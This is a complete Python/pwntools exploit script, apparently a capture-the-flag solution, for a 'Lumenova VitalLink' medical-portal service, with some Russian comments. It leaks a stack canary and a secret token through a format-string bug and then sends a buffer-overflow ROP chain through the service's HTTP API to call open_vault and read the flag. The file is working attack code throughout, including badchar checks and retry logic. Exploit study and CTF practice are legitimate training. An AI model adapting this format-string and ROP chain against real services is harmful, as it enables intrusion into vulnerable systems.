#!/usr/bin/env python3
"""
Lumenova VitalLink exploit

1) Format-string на label → canary (%N$p) + vault token (%M$s по адресу g_vault_token)
2) Sample overflow → ROP: pop rdi; ret → token → open_vault → /flag

Badchars: 0x0a 0x20 0x7c.
"""
from __future__ import annotations

import argparse
import re
import sys
import time

import requests

try:
    from pwn import ELF, ROP, context, p64, u64
except ImportError:
    print("pwntools required: pip install pwntools", file=sys.stderr)
    raise

BAD = {0x0A, 0x20, 0x7C}
PAD_TO_CANARY = 264
DECOY_MARKERS = ("n0t_th3_r34l", "tr1v14l", "0ld_chart")


def has_bad(value: int) -> bool:
    return any(b in BAD for b in p64(value))


def assert_clean(blob: bytes, what: str) -> None:
    hit = sorted({b for b in blob if b in BAD})
    if hit:
        raise ValueError(f"{what} contains badchars {[hex(x) for x in hit]}")


def find_pop_rdi(elf: ELF) -> int:
    g = ROP(elf).find_gadget(["pop rdi", "ret"])
    if not g:
        raise RuntimeError("pop rdi; ret not found")
    return g.address


def real_flag(text: str) -> str | None:
    for m in re.finditer(r"DataCity\{[^}]+\}", text or ""):
        flag = m.group(0)
        if any(x in flag for x in DECOY_MARKERS):
            continue
        return flag
    return None


def parse_hex_ptrs(text: str) -> list[int]:
    out: list[int] = []
    for tok in re.findall(r"0x[0-9a-fA-F]+|\(nil\)", text):
        out.append(0 if tok == "(nil)" else int(tok, 16))
    return out


class Portal:
    def __init__(self, base: str):
        base = base.strip()
        if "://" not in base:
            base = "http://" + base
        self.base = base.rstrip("/")
        self.s = requests.Session()
        self.sid: str | None = None

    def start(self) -> str:
        for _ in range(12):
            r = self.s.post(f"{self.base}/api/session", timeout=15)
            if r.status_code == 429:
                time.sleep(2)
                continue
            r.raise_for_status()
            data = r.json()
            if "session" not in data:
                raise RuntimeError(data)
            self.sid = data["session"]
            return data.get("output", "")
        raise RuntimeError("rate limited on /api/session")

    def label(self, raw: bytes) -> str:
        r = self.s.post(
            f"{self.base}/api/label",
            json={"session": self.sid, "label": raw.decode("latin-1")},
            timeout=15,
        )
        r.raise_for_status()
        return r.json().get("output", "")

    def sample(self, body: bytes) -> str:
        r = self.s.post(
            f"{self.base}/api/sample",
            json={"session": self.sid, "sample": body.hex()},
            timeout=15,
        )
        body_json = r.json()
        return body_json.get("output") or body_json.get("error") or ""


def find_buf_idx(portal: Portal) -> int:
    portal.start()
    out = portal.label(b"ABCDEFGH" + b".%p" * 40)
    marker = u64(b"ABCDEFGH")
    for i, val in enumerate(parse_hex_ptrs(out), 1):
        if val == marker:
            print(f"[+] label[] starts at format arg #{i}")
            return i
    raise RuntimeError(f"marker ABCDEFGH not found in:\n{out}")


def is_canonical_address(value: int) -> bool:
    # Адреса стека и библиотек лежат в канонических диапазонах
    # 0x0000000000000000-0x00007fffffffffff и
    # 0xffff800000000000-0xffffffffffffffff. Канарейка - случайные
    # 64 бита, поэтому обычно не попадает в них.
    return value < 0x0000800000000000 or value >= 0xFFFF800000000000


def find_canary_idx(portal: Portal, elf: ELF, max_n: int = 60) -> int:
    portal.start()
    out = portal.label((".%p" * max_n).encode())
    for i, val in enumerate(parse_hex_ptrs(out), 1):
        if not val or (val & 0xFF) != 0:
            continue
        if is_canonical_address(val):
            continue
        if elf.address <= val < elf.address + 0x20000:
            continue
        if val < 0x100000000:
            continue
        if has_bad(val):
            continue
        print(f"[+] canary-like value at format arg #{i}: {hex(val)}")
        return i
    raise RuntimeError(f"canary not found in:\n{out}")


def build_leak_label(buf_idx: int, canary_idx: int, token_addr: int) -> tuple[bytes, int]:
    for ptr_idx in range(buf_idx + 1, buf_idx + 60):
        need = (ptr_idx - buf_idx) * 8
        fmt = f"%{canary_idx}$p.%{ptr_idx}$s".encode() + b"\x00"
        if need < len(fmt):
            continue
        label = fmt + b"A" * (need - len(fmt)) + p64(token_addr)
        if len(label) <= 200:
            return label, ptr_idx
    raise RuntimeError("could not fit token pointer into label")


def parse_leak(out: str) -> tuple[int, int]:
    m = re.search(r"patient=(0x[0-9a-fA-F]+)\.(.*)", out, re.S)
    if not m:
        raise RuntimeError(f"failed to parse leak:\n{out}")
    canary = int(m.group(1), 16)
    raw = m.group(2).split("\n", 1)[0].encode("latin-1", errors="surrogateescape")
    token = u64(raw[:8].ljust(8, b"\x00"))
    return canary, token


def build_rop(elf: ELF, canary: int, token: int) -> bytes:
    pop_rdi = find_pop_rdi(elf)
    open_vault = elf.symbols["open_vault"]
    ret = pop_rdi + 1

    for name, value in (
        ("canary", canary),
        ("token", token),
        ("pop_rdi", pop_rdi),
        ("ret", ret),
        ("open_vault", open_vault),
    ):
        if has_bad(value):
            raise ValueError(f"{name}={hex(value)} has badchars")

    payload = b"B" * PAD_TO_CANARY
    payload += p64(canary)
    payload += p64(0)  # fake rbp
    payload += p64(pop_rdi)
    payload += p64(token)
    payload += p64(ret)
    payload += p64(open_vault)
    assert_clean(payload, "ROP payload")
    return payload


def exploit_once(
    url: str,
    elf: ELF,
    buf_idx: int,
    canary_idx: int,
) -> str | None:
    token_addr = elf.symbols["g_vault_token"]
    if has_bad(token_addr):
        raise SystemExit(f"g_vault_token address {hex(token_addr)} has badchars")

    portal = Portal(url)
    out0 = portal.start()
    if "LABEL>" not in out0:
        raise RuntimeError(f"bad session start:\n{out0}")

    label, ptr_idx = build_leak_label(buf_idx, canary_idx, token_addr)
    print(f"[*] leak label: canary=%{canary_idx}$p  token=%{ptr_idx}$s @ {hex(token_addr)}")
    print(f"    hex: {label.hex()}")

    ack = portal.label(label)
    canary, token = parse_leak(ack)
    print(f"[+] canary = {hex(canary)}")
    print(f"[+] token  = {hex(token)}")

    if has_bad(canary) or has_bad(token):
        print("[-] canary/token contains badchars — new session")
        return None

    payload = build_rop(elf, canary, token)
    out = portal.sample(payload)
    print(out)

    if "stack smashing" in (out or ""):
        print("[-] wrong canary index / pad")
        return None

    return real_flag(out or "")


def main() -> None:
    ap = argparse.ArgumentParser(description="Lumenova VitalLink portal exploit")
    ap.add_argument("binary", help="pulseparse ELF handout")
    ap.add_argument("url", help="http://IP:PORT или IP:PORT")
    ap.add_argument("--buf-idx", type=int, default=None, help="format arg index of label[]")
    ap.add_argument("--canary-idx", type=int, default=None, help="format arg index of canary")
    ap.add_argument("--tries", type=int, default=30, help="retries if token/canary has badchars")
    args = ap.parse_args()

    context.arch = "amd64"
    context.bits = 64
    context.log_level = "error"
    elf = ELF(args.binary, checksec=False)

    probe = Portal(args.url)
    buf_idx = args.buf_idx or find_buf_idx(probe)
    canary_idx = args.canary_idx or find_canary_idx(Portal(args.url), elf)

    last_err = "exploit failed"
    for attempt in range(1, args.tries + 1):
        print(f"\n=== attempt {attempt}/{args.tries} ===")
        try:
            flag = exploit_once(args.url, elf, buf_idx, canary_idx)
        except Exception as exc:
            last_err = str(exc)
            print(f"[-] {exc}")
            continue
        if flag:
            print(f"\n[+] FLAG: {flag}")
            return
        last_err = "no flag this attempt"

    raise SystemExit(last_err)


if __name__ == "__main__":
    main()
